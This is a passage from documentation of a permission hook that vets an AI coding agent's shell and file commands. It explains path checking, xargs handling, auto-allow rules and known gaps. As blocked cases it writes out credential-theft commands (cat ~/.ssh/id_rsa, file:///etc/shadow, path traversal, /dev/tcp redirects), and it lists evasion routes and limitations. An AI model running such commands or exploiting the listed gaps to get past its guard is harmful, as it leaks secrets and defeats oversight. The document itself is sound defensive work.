_ask_; now fixed.) A bare inner command from `{rg, grep, ag, fgrep, egrep}` gets
a synthetic `__xargs_input__` argument appended, so allow rules like `^rg\s`
(which require trailing content) still match `xargs rg`.

**Safety invariants preserved:**

- The structural allow guard runs on the **original** `xargs …` command before
  delegation, so `xargs rg $(cat /etc/passwd)` still downgrades to _ask_.
- Path-argument checking runs on the **inner** command.
  `xargs cat ~/.ssh/id_rsa` is denied the same way bare `cat ~/.ssh/id_rsa` is.
- The `-a FILE`/`--arg-file FILE` value and any `< FILE` read-redirect are
  re-checked as read paths before delegating, so `xargs -a ~/.ssh/id_rsa echo`
  and `xargs echo < ~/.ssh/id_rsa` can't dodge the read-path protection (they'd
  otherwise drop the path and surface as `echo` → _allow_).
- An explicit `xargs` entry in the **deny** bucket still fires before
  delegation.
- Bare `xargs` (no inner command) falls through to the _ask_ bucket entry as
  usual.
- Wrappers compose: `timeout 5 xargs rg` strips `timeout` → `xargs rg` →
  delegates to `rg` → allowed.

## Path-argument checking

A command that matches an allow-rule is still re-checked when it passes
file/directory paths as arguments. This runs for **every** allowed command, not
an enumerated subset — any reader that isn't explicitly listed (`tac`, `cut`,
`nl`, `rev`, `comm`, `colordiff`, the `csv*` tools, …) would otherwise leak
credential files past the deny-list. Every path argument — operand, redirect
target, and file-tool `file_path`/`notebook_path` alike, including `.`, `..`,
and bare relative names — is resolved to an absolute path against
`$CLAUDE_PROJECT_DIR` before matching, then run through the same source
priority. **Which rule set applies depends on whether the path is read or
written**:

- **Input** operands (paths the command reads) are resolved as a **Read**
  decision — so `cat ~/.ssh/id_rsa`, `tac ~/.aws/credentials`, and
  `sed 's/a/b/' ~/.aws/credentials` are all blocked even though
  `cat`/`tac`/`sed` are otherwise allowed.
- **Output** operands (paths the command writes, creates, or deletes) are
  resolved as a **mutating** decision (`Edit`) — so `rm ~/.ssh/id_rsa`,
  `sed -i … ~/.ssh/id_rsa`, and `cp a ~/.ssh/id_rsa` are governed by Edit
  rules, not Read rules.

The input/output split is per-argument and follows standard CLI conventions:

- read-only commands (`grep`, `cat`, `head`, `tail`, `cut`, `sort`, `uniq`,
  `comm`, `join`, `cmp`, `wc`, `ls`, `diff`, `file`, `stat`, `jq`, `rg`,
  `html2text`, `tr`, `iconv`, …) treat every operand as an **input**;
- `cp`, `install`, `ln`, and `rsync` treat the last operand (or cp/mv's
  `-t DIR`/`--target-directory[=]DIR`) as the **output** and the rest as inputs;
- `mv` treats its sources as **both** (read to move them, then removed) and its
  destination as output;
- `rm`, `rmdir`, `unlink`, `truncate`, `shred`, and `mkdir` treat every operand
  as an **output** (deleted/truncated/created);
- output-via-flag commands (`pandoc`, `mutool`, `yt-dlp` via `-o`/`--output[=]`,
  `unzip` via `-d`/`--directory[=]`, `wget` via `-O`/`--output-document[=]` or
  `-P`/`--directory-prefix[=]`, `curl` via `-o`/`--output[=]` or
  `--output-dir[=]`) treat the flag value as the **output** and the remaining
  operands as inputs;
- `pdftotext` and `tesseract` treat the first positional as the **input** and
  the second (when present) as the **output**;
- `sed -i` (in-place) treats its file operands as **outputs**;
- `sed`/`awk` (and their variants) treat their first operand as a script or
  program, not a path — it is skipped, and only the remaining file operands are
  checked;
- remote URL operands (`https://…`, any non-`file` `scheme://…`) are not
  filesystem paths and are skipped — so `yt-dlp -o vid.mp4 https://…/x.env` is
  not read as a path ending in `.env`. A `file:` URL (`file:///etc/shadow`,
  `file://localhost/…`, `file:/…`, even percent-encoded) addresses the local
  filesystem, so it is resolved to its path and checked like any other path;
- any other command keeps the conservative default: operands are **inputs**
  (Read), so an unrecognized reader can't leak credentials.

File-redirection targets are classified independently of the command: `<` is an
input (Read), `>`, `>>`, `>|`, `&>`, `&>>`, and `>& file` are outputs
(mutating) — so `cat a > ~/.ssh/id_rsa` is governed by Edit rules.
Heredoc delimiters (`<<`, `<<-`) and here-string content (`<<<`) are literal
strings, not file paths, so they are not checked.

A redirect attached to a **compound** command (`{ …; }`, `( … )`, `while`,
`for`, `if`, `case`, `function`) is emitted by rable as a separate node and is
path-checked the same way — `{ echo hi; } > ~/.bashrc` and
`while read x; done < ~/.ssh/id_rsa` are both caught, closing the previous gap
where a compound-node redirect was silently allowed.

- If the highest-priority source with an opinion on that path says
  **deny**/**ask**, the command is denied/asked.
- A higher-priority file can override this by explicitly **allowing** the path
  for the matching tool (`Read` for inputs, `Edit` for outputs) — e.g.
  `permissions.local.json` with `Read: ["^~/\\.ssh/.*"]` re-allows
  `cat ~/.ssh/id_rsa`.
- A harmless `echo ~/.ssh/id_rsa` is also caught; that false positive errs on
  the safe side.

Tokenisation is quote-aware and each argument is unquoted before matching, so
embedded quotes can't dodge the check — `cat ~/".ssh"/id_rsa` resolves to
`~/.ssh/id_rsa` and is denied. Every path — operand, redirect target, and
file-tool path alike, including `.`, `..`, and bare relative names — is
expanded (`~`) and resolved lexically to an absolute, normalized path (`..`
collapsed, leading slash runs collapsed, `file:` URLs mapped to their local
path, relative paths resolved against `$CLAUDE_PROJECT_DIR` — falling back
to the hook process's working directory when unset — no symlink resolution)
*before* matching — otherwise a traversal like `cat ~/decoy/../.ssh/id_rsa`
would reach `~/.ssh/id_rsa`, and `cat //etc/shadow` or
`cat file:///etc/shadow` would address `/etc/shadow`, without ever
string-matching the deny pattern anchored on the real path.

## cp/rm/rmdir/mv/tee/gio-trash project-relative auto-allow

`cp`, `rm`, `rmdir`, `mv`, `tee`, and `gio trash` have no static allow-rule (a
bare `rm` or `cp` is too broad to allow-list globally), so by default they fall
through to _ask_. As a narrower alternative, the hook auto-allows one of these
commands when **every** positional argument (source and destination alike,
including `cp`/`mv`'s `-t DIR`/`--target-directory=DIR`) resolves either to a
path inside `$CLAUDE_PROJECT_DIR` or to a path outside it that is explicitly
allow-listed for mutation (e.g. the global `^/tmp/` allow — so `cp /tmp/a /tmp/b`
is auto-allowed), and none of the resolved paths are:

- **specifically protected** — the same input/output-aware rule check described
  above: a deny/ask on a **read** operand fires for `Read`, and on a
  **written/deleted** operand fires for `Edit` (e.g. a project file
  matched by a `.env`/credential pattern);
- **inside `.claude/` or `.git`** (at any depth) — a bulk `cp -r .claude
  backup` or `rm -rf .git` can't be vetted per-file the way a single credential
  path can, so these fall through to the normal _ask_ default instead of being
  silently allowed. An explicit allow rule under a mutating file tool for the
  specific path is the one exception (e.g. the template's
  `^{global-conf-dir}/.+\.md$` and `^{project-dir}/.+\.md$` allows — so
  `tee .claude/notes.md` is auto-allowed but `cp .claude/settings.json
  backup` still asks). (`rm -rf .git`
  is never auto-*denied* by this check — a deliberate one is still just an
  _ask_ away.)
- **not git-tracked** — every operand must be committed or staged (checked via
  `git ls-files` against `$CLAUDE_PROJECT_DIR`). Gitignored files, brand-new
  untracked files, and non-repo / git-error / timeout cases all fall through to
  _ask_, since none of them can be restored from version control. A path that
  resolves to a directory is tracked if it contains any tracked file. This
  makes `cp foo.py new.py`, `mv old.py new.py`, or `rm newfile` on a
  not-yet-committed file prompt — an explicit allow rule under a mutating file
  tool (`Edit`, e.g. in
  `permissions.local.json`) carves out an exception: such a path is trusted to
  be modified/deleted, version-controlled or not, so it is exempt from the
  git-tracked gate. A `Read` allow does **not** exempt — read access is not
  permission to delete. A deny/ask on the path still wins.
- **the project root itself is removed** — an operand that resolves to
  `$CLAUDE_PROJECT_DIR` itself on `rm`/`rmdir`/`gio trash` (or as a `mv`
  source) is **denied** outright, never merely asked: deleting or moving the
  project directory never makes sense. (`cp` is unaffected — it reads its
  source, so `cp -r . backup` is not a hard deny.)

This check only runs as a fallback when no `permissions.json` rule already has
an opinion on the whole command — an explicit `ask`/`deny` on `rm`/`cp`/`mv`/
`gio trash` in policy still wins outright. It requires `$CLAUDE_PROJECT_DIR` to
be set; if it isn't, these commands fall through to _ask_ as before. Relative
arguments are resolved against `$CLAUDE_PROJECT_DIR` (falling back to the hook
process's working directory), the same base `sed -i` path resolution uses. The
usual **structural allow guard** still applies afterward, so
`rm $(cat list.txt)` or `cp file > /dev/tcp/...` downgrade to _ask_ regardless
of how safe the plain arguments look.

## Limitations

- **Self-protection only covers files under `.claude/`.** The guard forces _ask_
  on edits to the deployed hook (scripts, dependency spec, schema,
  `settings.json` registration, policy files) under any `.claude/` directory —
  see [Self-protection guard](#self-protection-guard-hard-coded). It does **not**
  cover the repo source-of-truth copies under `agent-templates/…` (by design —
  those are edited during development), nor a hook deployed outside a `.claude/`
  directory. It also can't stop a process that bypasses the hook entirely
  (direct filesystem writes from outside Claude Code). Treat write access to the
  hook's own source on disk as equivalent to full policy control.
- **Unparseable Bash input fails closed to _ask_.** `ParseError`/
  `MatchedPairError` → ask, which can prompt on commands that aren't actually
  dangerous — a conservative over-ask, never a silent bypass.
- **`<>` read/write redirection is not flagged** by the structural allow guard
  (parity with the legacy gap — a truncating-open on an existing file).
- **`cond` negation `!` is dropped by rable** inside `[[ … ]]`. Lossy, but
  irrelevant to permissions (no command executes in a `cond`).
- **Bundled short-option value parsing** in the cp/rm/rmdir/mv/tee/gio-trash
  project-relative check only special-cases `-t`/`--target-directory` on `cp`
  and `mv` (space, `-tDIR`, `--target-directory=DIR`, and bundled `-rtDIR`
  forms are all recognized for those two). Any other value-taking short flag,
  on any command, isn't parsed and falls through to _ask_ — never a silent
  bypass.
- **Bare flow keywords fail closed under rable 0.2.2.** `do`/`then`/`else`/
  `elif`/`;;` and `if`/`while`/`until`/`for`/`done`/`fi`/`esac`/`case` all raise
  `ParseError` and **ask**. A deliberate consequence of the "trust the parser"
  policy.
- **The git-tracked gate runs one `git ls-files` subprocess per fallback
  evaluation.** This applies to each auto-allowed `cp`/`rm`/`rmdir`/`mv`/`tee`/
  `gio trash`, and to each mutating file-tool call (`Edit`, plus `Write`/
  `NotebookEdit`, which match as `Edit`) that isn't a `~`-backup and isn't a
  create. `Read` never reaches the gate. It fails
  closed (→ _ask_) if `git` is missing, the project isn't a repo, or the call
  times out.
